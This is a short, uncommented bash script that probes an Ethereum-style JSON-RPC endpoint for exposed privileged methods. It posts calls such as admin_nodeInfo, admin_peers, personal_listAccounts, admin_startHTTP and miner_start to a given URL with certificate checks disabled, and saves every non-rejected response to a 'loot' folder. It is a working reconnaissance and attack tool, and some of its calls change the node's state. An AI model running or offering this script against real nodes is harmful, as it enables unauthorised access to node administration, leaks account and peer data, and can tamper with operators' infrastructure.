#!/usr/bin/env bash
set -u; U=${1:?url}; L=${WY_LOOT:-${WY_T:-/tmp/delen}/loot}; mkdir -p "$L"
J='Content-Type: application/json'
while read -r M; do
  R=$(curl -sk -m 10 -X POST -H "$J" -d "{\"jsonrpc\":\"2.0\",\"id\":1,\"method\":\"$M\",\"params\":[]}" "$U" 2>/dev/null)
  if grep -q '"result":null' <<<"$R" || grep -qiE '32601|not supported|method not found' <<<"$R"; then echo "-    $M"
  else echo "RPC-ADMIN $M -> ${R:0:170}"; echo "$R" >> "$L/rpc-admin.txt"; fi
done <<'EOF'
admin_nodeInfo
admin_peers
admin_datadir
admin_startHTTP
personal_listAccounts
miner_start
debug_traceBlockByNumber
debug_getRawBlock
trace_block
clique_getSigners
engine_exchangeCapabilities
ots_getBlockTransactions
EOF
